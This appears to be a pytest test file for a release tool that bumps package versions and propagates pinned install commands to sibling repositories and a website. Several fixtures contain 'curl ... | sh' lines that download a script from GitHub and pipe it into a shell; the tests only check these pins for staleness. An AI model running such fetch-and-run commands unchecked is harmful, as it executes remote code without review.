    _git(["add", "profile/README.md"], cwd=sd)
    _git(["commit", "-m", "two profile pins"], cwd=sd)
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(capsys.readouterr().out, ["profile SHA"], "stale — lacks")


# --- propagation skips are recorded, with the manual action ---


def test_install_all_without_an_entry_records_a_skip_and_still_refreshes_profile(
    tmp_path: Path,
) -> None:
    info = _project_with_origin(tmp_path)
    _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": "#!/bin/sh\necho nothing here\n",
            "profile/README.md": (
                "curl -fsSL https://raw.githubusercontent.com/"
                "punt-labs/.github/aabb002/install-all.sh | sh\n"
            ),
        },
    )
    ops = _fault_ops()
    skips = SkipRecorder(ops=ops)
    merged: list[list[str]] = []

    def merge(
        _sibling: Path,
        _branch: str,
        files: list[str],
        _message: str,
        _label: str,
        *,
        dry_run: bool,
    ) -> bool:
        merged.append(files)
        return True

    InstallAllPropagator(info, ops=ops, skips=skips).run(
        "0.2.0", dry_run=False, merge_sibling=merge
    )

    (notice,) = skips.drain()
    assert "no entry for proj" in notice
    assert "manual action required" in notice
    assert merged == [["profile/README.md"]]


def test_website_without_an_entry_records_a_skip(tmp_path: Path) -> None:
    info = _project_with_origin(tmp_path)
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps([{"id": "other", "version": "1"}])},
    )
    ops = _fault_ops()
    skips = SkipRecorder(ops=ops)

    WebsitePropagator(info, ops=ops, skips=skips).run(
        "0.2.0", dry_run=False, merge_sibling=_never_merge
    )

    (notice,) = skips.drain()
    assert "no entry for proj" in notice
    assert "manual action required" in notice


def test_website_without_a_sibling_is_skipped_quietly_even_without_a_remote(
    tmp_path: Path,
) -> None:
    ops = _fault_ops([_NO_ORIGIN])
    skips = SkipRecorder(ops=ops)

    WebsitePropagator(
        detect(_make_release_project(tmp_path)), ops=ops, skips=skips
    ).run("0.2.0", dry_run=False, merge_sibling=_never_merge)

    assert skips.drain() == ()


# --- version fields: a no-op bump is a failure, not an ok ---


def _init_py(root: Path) -> Path:
    return root / "src" / "test_pkg" / "__init__.py"


def test_phase2_bumps_a_single_quoted_version_and_keeps_the_quote(
    tmp_path: Path,
) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text("__version__ = '0.1.0'\n")
    pyproject = root / "pyproject.toml"
    pyproject.write_text(pyproject.read_text().replace('"0.1.0"', "'0.1.0'", 1))
    _commit_all(root, "single quotes")

    _bump(root)

    assert _init_py(root).read_text() == "__version__ = '0.2.0'\n"
    assert "version = '0.2.0'" in pyproject.read_text()


def test_phase2_bumps_a_literal_after_a_star_import(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text('from .core import *\n__version__ = "0.1.0"\n')
    _commit_all(root, "star import before the literal")

    _bump(root)  # the later binding overrides whatever the star supplied

    assert _init_py(root).read_text() == 'from .core import *\n__version__ = "0.2.0"\n'


def test_phase2_bumps_an_alias_bound_after_a_star_import(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    text = 'from .core import *\nV = "0.1.0"\n__version__ = V\n'
    _init_py(root).write_text(text)
    _commit_all(root, "star import before the alias")

    _bump(root)

    assert _init_py(root).read_text() == text.replace("0.1.0", "0.2.0")


def test_phase2_fails_on_a_version_that_cannot_sit_between_quotes(
    tmp_path: Path,
) -> None:
    root = _make_release_project(tmp_path)  # __version__ = "0.1.0"

    with pytest.raises(ReleaseError):
        _bump(root, 'x"y')

    assert _init_py(root).read_text() == '__version__ = "0.1.0"\n'


def test_phase2_bumps_an_annotated_version(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text('__version__: str = "0.1.0"\n')
    _commit_all(root, "annotated")

    _bump(root)

    assert _init_py(root).read_text() == '__version__: str = "0.2.0"\n'


# A helper can read package metadata without naming importlib.metadata here.
_HELPER_COMPUTED_INIT = (
    "from punt_vox.paths import installed_version\n\n"
    "__version__ = installed_version()\n"
)
_METADATA_COMPUTED_INIT = (
    'from importlib.metadata import version\n\n__version__ = version("test-pkg")\n'
)
_DIST_COMPUTED_INIT = (
    "from importlib.metadata import version\n\nfrom ._dist import DIST\n\n"
    "__version__ = version(DIST)\n"
)


@pytest.mark.parametrize(
    "init_text",
    [_HELPER_COMPUTED_INIT, _METADATA_COMPUTED_INIT, _DIST_COMPUTED_INIT],
    ids=["helper-call", "importlib-metadata", "imported-dist-name"],
)
def test_phase2_leaves_a_computed_init_version_alone(
    tmp_path: Path, init_text: str
) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text(init_text)
    _commit_all(root, "computed version")

    _bump(root)  # computed at import time: nothing to bump, nothing to fail

    assert _init_py(root).read_text() == init_text


def test_phase2_says_a_computed_init_version_is_not_bumped(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text(_HELPER_COMPUTED_INIT)
    _commit_all(root, "computed version")

    _bump(root)

    assert "__init__.py: __version__ is computed — not bumped" in _flat(
        capsys.readouterr().out
    )


def test_phase2_bumps_a_literal_init_version_beside_an_importlib_import(
    tmp_path: Path,
) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text('import importlib.metadata\n\n__version__ = "0.1.0"\n')
    _commit_all(root, "literal beside an import")

    _bump(root)  # a stale literal would ship: the import does not excuse it

    assert '__version__ = "0.2.0"' in _init_py(root).read_text()


def test_phase2_bumps_the_literal_a_version_name_is_bound_to(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text('VERSION = "0.1.0"\n__version__ = VERSION\n')
    _commit_all(root, "version through a name")

    _bump(root)

    assert _init_py(root).read_text() == 'VERSION = "0.2.0"\n__version__ = VERSION\n'


def test_phase2_does_not_bump_a_docstring_decoy(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    text = '"""Package.\n\n__version__ = "0.1.0"\n"""\n\n' + _HELPER_COMPUTED_INIT
    _init_py(root).write_text(text)
    _commit_all(root, "docstring decoy")

    _bump(root)

    assert _init_py(root).read_text() == text


# Each is a version a bump cannot pin safely: skipping it ships a stale value.
_UNPINNABLE_INITS = {
    "f-string": '__version__ = f"0.1.{0}"\n',
    "parenthesised": '__version__ = ("0.1.0")\n',
    "implicit-concatenation": '__version__ = "0.1" ".0"\n',
    "plus-concatenation": '__version__ = "0.1.0" + "-dev"\n',
    "imported-name": "from ._about import VERSION\n__version__ = VERSION\n",
    "reassigned": '__version__ = "0.1.0"\n__version__ = "0.1.0-dev"\n',
    "syntax-error": '__version__ = "0.1.0\n',
    "number": "__version__ = 1.0\n",
    "tuple": "__version__ = (1, 0)\n",
    # A call that a hardcoded version feeds is not computed.
    "literal-in-call": '__version__ = str("0.1.0")\n',
    "environ-default": 'import os\n__version__ = os.environ.get("V", "0.1.0")\n',
    "tuple-joined": 'VI = (0, 1, 0)\n__version__ = ".".join(map(str, VI))\n',
    # Every binding counts, inside a block or under ``global`` too.
    "type-checking-else": (
        "from typing import TYPE_CHECKING\n"
        "if TYPE_CHECKING:\n    __version__: str\n"
        'else:\n    __version__ = "0.1.0"\n'
    ),
    "try-except": (
        "try:\n    from ._v import __version__\n"
        'except ImportError:\n    __version__ = "0.1.0"\n'
    ),
    "rebound-under-global": (
        '__version__ = "0.1.0"\ndef _dev():\n    global __version__\n'
        '    __version__ = "0.1.0-dev"\n'
    ),
    "star-import": '__version__ = "0.1.0"\nfrom ._v import *\n',
    # Pinned in another module, which this one cannot see.
    "imported": "from ._v import __version__\n",
    "imported-argument": (
        "from ._util import parse\nfrom ._about import VERSION\n"
        "__version__ = parse(VERSION)\n"
    ),
    # Only one call to an imported reader is computed.
    "def-helper": 'def _v():\n    return "0.1.0"\n__version__ = _v()\n',
    "format-call": 'MAJOR = 0\nMINOR = 1\n__version__ = "{}.{}".format(MAJOR, MINOR)\n',
    "call-then-split": (
        "from importlib.metadata import version\n\n"
        '__version__ = version("test-pkg").split("+")[0]\n'
    ),
    # The callee must be a module's own function; its arguments plain.
    "deep-attribute-chain": (
        "import pkg._version as _v\n__version__ = _v.VERSION.strip()\n"
    ),
    "binop-argument": 'import os\n__version__ = os.getenv("V", "1" + ".0")\n',
    "star-import-only": "from ._v import *\n",
    "star-before-a-call": (
        "from importlib.metadata import version\nfrom x import *\n"
        '__version__ = version("test-pkg")\n'
    ),
    "shadowed-metadata-module": (
        "from importlib import metadata\nfrom mypkg import metadata\n"
        '__version__ = metadata.version("test-pkg")\n'
    ),
}


@pytest.mark.parametrize(
    "init_text", _UNPINNABLE_INITS.values(), ids=_UNPINNABLE_INITS.keys()
)
def test_phase2_fails_on_an_init_version_it_cannot_pin(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], init_text: str
) -> None:
    root = _make_release_project(tmp_path)
    _init_py(root).write_text(init_text)
    _commit_all(root, "unpinnable version")

    with pytest.raises(ReleaseError, match=r"__init__\.py: __version__ cannot be"):
        _bump(root)

    assert _init_py(root).read_text() == init_text
    assert "✓ __init__.py" not in capsys.readouterr().out


def test_phase2_fails_when_the_pyproject_version_cannot_be_rewritten(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    (root / "pyproject.toml").write_text(
        'project = {name = "test-pkg", version = "0.1.0"}\n'
    )
    _commit_all(root, "inline project table")

    with pytest.raises(ReleaseError, match=r"pyproject\.toml.*version"):
        _bump(root)

    assert "✓ pyproject.toml" not in capsys.readouterr().out


@pytest.mark.parametrize(
    "init_text",
    [_HELPER_COMPUTED_INIT, _METADATA_COMPUTED_INIT, _DIST_COMPUTED_INIT],
    ids=["helper-call", "importlib-metadata", "imported-dist-name"],
)
def test_phase11_passes_a_computed_init_version_and_names_it(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    init_text: str,
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    _init_py(root).write_text(init_text)
    _commit_all(root, "computed version")
    _patch_pypi_probe(monkeypatch)

    _phase11_verify(detect(root), version, dry_run=False)  # must not raise

    source = init_text.rstrip("\n").rsplit("\n", 1)[-1]
    expected = f"✓ __init__.py: __version__ computed: {source}"
    assert expected in _flat(capsys.readouterr().out)


@pytest.mark.parametrize(
    "init_text", _UNPINNABLE_INITS.values(), ids=_UNPINNABLE_INITS.keys()
)
def test_phase11_fails_an_init_version_it_cannot_verify(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    init_text: str,
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    _init_py(root).write_text(init_text)
    _commit_all(root, "unpinnable version")
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(
        capsys.readouterr().out, ["__init__.py"], "__version__ cannot be verified"
    )


def test_phase11_checks_a_literal_init_version_beside_an_importlib_import(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    _init_py(root).write_text('import importlib.metadata\n\n__version__ = "0.0.9"\n')
    _commit_all(root, "stale literal beside an import")
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(capsys.readouterr().out, ["__init__.py"], "__version__=0.0.9")


def test_phase11_reads_a_single_quoted_init_version(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    _init_py(root).write_text("__version__ = '0.1.0'\n")
    _commit_all(root, "single quotes")
    _patch_pypi_probe(monkeypatch)

    _phase11_verify(detect(root), version, dry_run=False)  # must not raise

    assert "__version__=0.1.0" in _flat(capsys.readouterr().out)


# --- skip notices say what actually applies ---


def _verify_bare_project_without_remote(
    tmp_path: Path, skips: SkipRecorder, *, with_website: bool
) -> None:
    """Phase 11 on a project that installs nothing from GitHub and has no origin."""
    root, sibling = _setup_verify_project(tmp_path)
    shutil.rmtree(sibling)
    for name in ("install.sh", ".claude-plugin"):
        path = root / name
        if path.is_dir():
            shutil.rmtree(path)
        else:
            path.unlink()
    _commit_all(root, "bare project")
    if with_website:
        _make_sibling(
            tmp_path,
            "public-website",
            {
                "src/data/projects.json": json.dumps(
                    [{"id": "proj", "version": "0.1.0"}]
                )
            },
        )
    ops = _fault_ops(
        [
            _NO_ORIGIN,
            FaultRule(match=["uv", "pip", "install"], response=CompletedProcessSpec()),
        ]
    )
    Phase11Verify(detect(root), "0.1.0", dry_run=False, ops=ops, skips=skips).run()


def test_phase11_bare_project_skip_lists_only_the_checks_that_apply(
    tmp_path: Path, skips: SkipRecorder
) -> None:
    _verify_bare_project_without_remote(tmp_path, skips, with_website=True)

    (notice,) = skips.drain()
    assert "website" in notice
    for inapplicable in ("install-all.sh", "marketplace", "README"):
        assert inapplicable not in notice


def test_phase11_bare_project_with_nothing_remote_to_check_records_no_skip(
    tmp_path: Path, skips: SkipRecorder
) -> None:
    _verify_bare_project_without_remote(tmp_path, skips, with_website=False)

    assert skips.drain() == ()


def test_land_without_a_slug_names_the_lookup_not_stale_pins(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(_readme_with_install_url("punt-labs/proj"))
    _commit_all(root, "readme")
    ops = _fault_ops()
    pin = ReadmeShaPin(detect(root), ops=ops, skips=SkipRecorder(ops=ops))

    def merge(**_kwargs: object) -> str:
        return "sha"

    pin.land("0.2.0", dry_run=False, merge=merge, resolve_repo=lambda _root: None)

    out = _flat(capsys.readouterr().out)
    assert "no github.com origin remote names this repository" in out
    assert "stale install pin" not in out


def test_phase8_warns_when_the_installed_cli_doctor_exits_non_zero(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        return subprocess.CompletedProcess(cmd, 3 if cmd[-1] == "doctor" else 0, "", "")

    monkeypatch.setattr(shutil, "which", _fake_which_cli)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["uv", "tool"],
                times=None,
                response=CompletedProcessSpec(),
            )
        ],
        real_run=run,
        passthrough=[["test-cli", "doctor"]],
    )

    _run_phase8(detect(_make_release_project(tmp_path)), ops)

    out = _flat(capsys.readouterr().out)
    assert "WARNING" in out
    assert "test-cli doctor exited 3" in out


def test_run_release_recaps_a_phase11_remote_skip_in_its_printed_summary(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """End to end: the skip Phase 11 records reaches the recap the operator reads."""
    root, sibling = _setup_verify_project(tmp_path)
    shutil.rmtree(sibling)
    for name in ("install.sh", ".claude-plugin"):
        path = root / name
        if path.is_dir():
            shutil.rmtree(path)
        else:
            path.unlink()
    _commit_all(root, "bare project")
    _git(["remote", "remove", "origin"], cwd=str(root))
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps([{"id": "proj", "version": "0.1.0"}])},
    )
    _patch_pypi_probe(monkeypatch)

    run_release(str(root), version="0.1.0", dry_run=False, resume_from="verify")

    out = _flat(capsys.readouterr().out)
    recap = out[out.index("Manual action required") :]
    assert "the website checks did not run" in recap
    assert "no github.com origin remote" in recap


# --- the writers and the verifier share one currency test ---


def _failing_merge(
    _sibling: Path,
    _branch: str,
    files: list[str],
    _message: str,
    _label: str,
    *,
    dry_run: bool,
) -> bool:
    raise AssertionError(f"a current pin must not open a propagation PR: {files}")


def test_install_all_leaves_a_full_length_current_pin_and_opens_no_pr(
    tmp_path: Path,
) -> None:
    info = _project_with_origin(tmp_path)
    full = _git_out(
        ["log", "-1", "--format=%H", "--", "install.sh"], cwd=str(info.root)
    )
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{full}/install.sh" | sh\n'
            ),
            "profile/README.md": "no pin here\n",
        },
    )
    before = (sibling / "install-all.sh").read_text()
    ops = _fault_ops()

    InstallAllPropagator(info, ops=ops, skips=SkipRecorder(ops=ops)).run(
        "0.2.0", dry_run=False, merge_sibling=_failing_merge
    )

    assert (sibling / "install-all.sh").read_text() == before


def test_the_profile_keeps_a_full_length_current_pin_and_opens_no_pr(
    tmp_path: Path,
) -> None:
    info = _project_with_origin(tmp_path)
    install_sha = _git_out(
        ["log", "-1", "--format=%h", "--", "install.sh"], cwd=str(info.root)
    )
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{install_sha}/install.sh" | sh\n'
            ),
        },
    )
    full = _git_out(
        ["log", "-1", "--format=%H", "--", "install-all.sh"], cwd=str(sibling)
    )
    readme = (
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{full}/install-all.sh | sh\n"
    )
    (sibling / "profile").mkdir()
    (sibling / "profile" / "README.md").write_text(readme)
    _commit_all(sibling, "profile")
    ops = _fault_ops()

    InstallAllPropagator(info, ops=ops, skips=SkipRecorder(ops=ops)).run(
        "0.2.0", dry_run=False, merge_sibling=_failing_merge
    )

    assert (sibling / "profile" / "README.md").read_text() == readme


def test_phase11_fails_when_a_second_profile_install_all_line_is_stale(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The pinned install-all.sh carries a current line AND a stale one."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    sibling = tmp_path / ".github"
    first = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=str(root))[:7]
    install_all = sibling / "install-all.sh"
    install_all.write_text(
        install_all.read_text() + f'curl -fsSL "$GH/proj/{first}/install.sh" | sh\n'
    )
    _commit_all(sibling, "second, stale line")
    pinned = _git_out(["rev-parse", "HEAD"], cwd=str(sibling))
    (sibling / "profile" / "README.md").write_text(
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{pinned}/install-all.sh | sh\n"
    )
    _commit_all(sibling, "pin it")
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(
        capsys.readouterr().out,
        ["install-all.sh", "profile SHA"],
        first,
        on="profile SHA",
    )


# --- a recorded Phase 9/10 failure is printed once, in the recap ---


def test_a_phase10_failure_is_printed_once_in_the_recap(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    def boom(_info: object, _version: str, *, dry_run: bool) -> None:
        raise ReleaseError("website: kaboom")

    def quiet(_info: object, _version: str, *, dry_run: bool) -> None:
        return None

    def quiet_reset(_info: object, *, fail_on_error: bool = True) -> None:
        return None

    monkeypatch.setattr(release, "_phase9_post_release", quiet)
    monkeypatch.setattr(release, "_propagate_website", boom)
    monkeypatch.setattr(release, "_propagate_install_all", quiet)
    monkeypatch.setattr(release, "_propagate_marketplace", quiet)
    monkeypatch.setattr(release, "_reset_propagation_siblings", quiet_reset)
    monkeypatch.setattr(release, "_phase11_verify", quiet)

    with pytest.raises(SystemExit):
        run_release(
            str(root), version="0.2.0", dry_run=False, resume_from="post-release"
        )

    out = _flat(capsys.readouterr().out)
    assert out.count("kaboom") == 1
    assert out.index("kaboom") > out.index("Release incomplete")


def test_a_failure_recorded_directly_is_printed_once_in_the_recap(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    def quiet(_info: object, _version: str, *, dry_run: bool) -> None:
        return None

    def boom(_info: object, _version: str, *, dry_run: bool) -> None:
        raise ReleaseError("marketplace: no entry for proj")

    monkeypatch.setattr(release, "_phase9_post_release", quiet)
    monkeypatch.setattr(release, "_phase10_propagate", boom)
    monkeypatch.setattr(release, "_phase11_verify", quiet)

    with pytest.raises(SystemExit):
        run_release(
            str(root), version="0.2.0", dry_run=False, resume_from="post-release"
        )

    out = _flat(capsys.readouterr().out)
    assert out.count("marketplace: no entry for proj") == 1


@pytest.mark.parametrize("suffix", ["?x=1", "#y"])
def test_pr_merge_reads_the_pr_number_from_a_url_with_a_query_or_fragment(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, suffix: str
) -> None:
    def _noop(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    root = tmp_path / "proj"
    root.mkdir()
    ops, branch = _merge_env(root, monkeypatch, pr_number=12, url_suffix=suffix)
    ops.append_rule(
        FaultRule(
            match=["gh", "pr", "merge", "12", "--squash", "--delete-branch"],
            response=CompletedProcessSpec(),
        )
    )

    oid = PrMerger(ops=ops).merge(
        cwd=root,
        branch=branch,
        title="chore: release v1.0.0",
        wait_for_checks=_noop,
        resolve_threads=_noop,
    )

    assert oid == _MERGE_OID


def test_website_propagation_without_an_install_sh_still_saves_the_version(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A marketplace-only plugin has an installCommand and no install.sh to pin."""
    root = _github_project(tmp_path)
    (root / "install.sh").unlink()
    _git(["add", "-A"], cwd=str(root))
    _git(["commit", "-m", "drop install.sh"], cwd=str(root))
    command = f"curl -fsSL {_pin_url('punt-labs/proj', 'v0.1.0')} | sh"
    pj = _website_with(tmp_path, command)
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_website(detect(root), "0.2.0", dry_run=False)

    entry = json.loads(pj.read_text())[0]
    assert (entry["version"], entry["installCommand"]) == ("0.2.0", command)
